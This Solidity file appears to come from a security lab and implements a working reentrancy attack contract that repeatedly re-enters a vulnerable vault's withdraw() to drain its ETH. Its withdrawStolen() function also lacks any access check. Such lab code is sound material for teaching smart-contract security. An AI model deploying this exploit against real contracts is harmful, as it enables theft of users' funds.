// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

// FOR EDUCATIONAL/RESEARCH USE IN LOCAL BLOCKCHAIN ONLY

/**
 * @title IVulnerableVault
 * @dev Minimal interface for interacting with VulnerableVault.
 */
interface IVulnerableVault {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
    function getBalance(address account) external view returns (uint256);
}

/**
 * @title ReentrancyAttacker
 * @author Security Research Team
 * @notice Demonstrates a classic reentrancy attack against VulnerableVault.
 *         FOR EDUCATIONAL/RESEARCH USE IN LOCAL BLOCKCHAIN ONLY.
 * @dev The attack works as follows:
 *      1. The attacker deposits a small amount of ETH into the vault.
 *      2. attack() calls withdraw() on the vault.
 *      3. The vault sends ETH to this contract, triggering receive().
 *      4. receive() calls withdraw() again before the vault has updated
 *         the attacker's balance – this is the reentrancy exploit.
 *      5. Steps 3–4 repeat up to MAX_REENTRANT_CALLS times or until
 *         the vault is drained.
 */
contract ReentrancyAttacker {
    /// @notice The vulnerable vault being attacked
    IVulnerableVault public immutable vault;

    /// @notice Number of reentrant withdraw calls executed in this attack
    uint256 public attackCount;

    /// @dev Maximum number of reentrant iterations to prevent out-of-gas
    uint256 private constant MAX_REENTRANT_CALLS = 10;

    /// @dev Amount deposited / withdrawn per call, set during attack()
    uint256 private _attackAmount;

    // -------------------------------------------------------------------------
    // Events
    // -------------------------------------------------------------------------

    event AttackStarted(address indexed vault, uint256 depositAmount);
    event ReentrantCall(uint256 indexed callNumber, uint256 vaultBalance);
    event AttackCompleted(uint256 totalCalls, uint256 stolenBalance);

    // -------------------------------------------------------------------------
    // Constructor
    // -------------------------------------------------------------------------

    /**
     * @param vaultAddress Address of the VulnerableVault to attack.
     */
    constructor(address vaultAddress) {
        require(vaultAddress != address(0), "ReentrancyAttacker: zero address");
        vault = IVulnerableVault(vaultAddress);
    }

    // -------------------------------------------------------------------------
    // Attack Logic
    // -------------------------------------------------------------------------

    /**
     * @notice Initiate the reentrancy attack.
     * @dev The caller must send ETH which is deposited into the vault first.
     *      The receive() callback does the repeated re-entry.
     */
    function attack() external payable {
        require(msg.value > 0, "ReentrancyAttacker: send ETH to attack");

        attackCount = 0;
        _attackAmount = msg.value;

        // Deposit into the vulnerable vault so we have a valid balance
        vault.deposit{value: msg.value}();

        emit AttackStarted(address(vault), msg.value);

        // First withdraw – triggers the reentrancy chain via receive()
        vault.withdraw(_attackAmount);

        emit AttackCompleted(attackCount, address(this).balance);
    }

    /**
     * @notice Fallback triggered when the vault sends ETH back.
     * @dev Each invocation re-enters vault.withdraw() as long as:
     *      - The vault still holds enough ETH, AND
     *      - We have not exceeded MAX_REENTRANT_CALLS.
     */
    receive() external payable {
        uint256 vaultBalance = address(vault).balance;
        emit ReentrantCall(attackCount, vaultBalance);

        if (attackCount < MAX_REENTRANT_CALLS && vaultBalance >= _attackAmount) {
            attackCount++;
            vault.withdraw(_attackAmount);
        }
    }

    // -------------------------------------------------------------------------
    // View Helpers
    // -------------------------------------------------------------------------

    /**
     * @notice Returns this contract's current ETH balance.
     * @return ETH balance in wei.
     */
    function getAttackerBalance() external view returns (uint256) {
        return address(this).balance;
    }

    /**
     * @notice Returns attack statistics.
     * @return count  Number of reentrant calls made.
     * @return balance  ETH balance stolen by this contract.
     */
    function getAttackStats() external view returns (uint256 count, uint256 balance) {
        count = attackCount;
        balance = address(this).balance;
    }

    /**
     * @notice Allows the deployer to withdraw stolen ETH for analysis.
     */
    function withdrawStolen() external {
        (bool ok, ) = msg.sender.call{value: address(this).balance}("");
        require(ok, "ReentrancyAttacker: withdraw failed");
    }
}
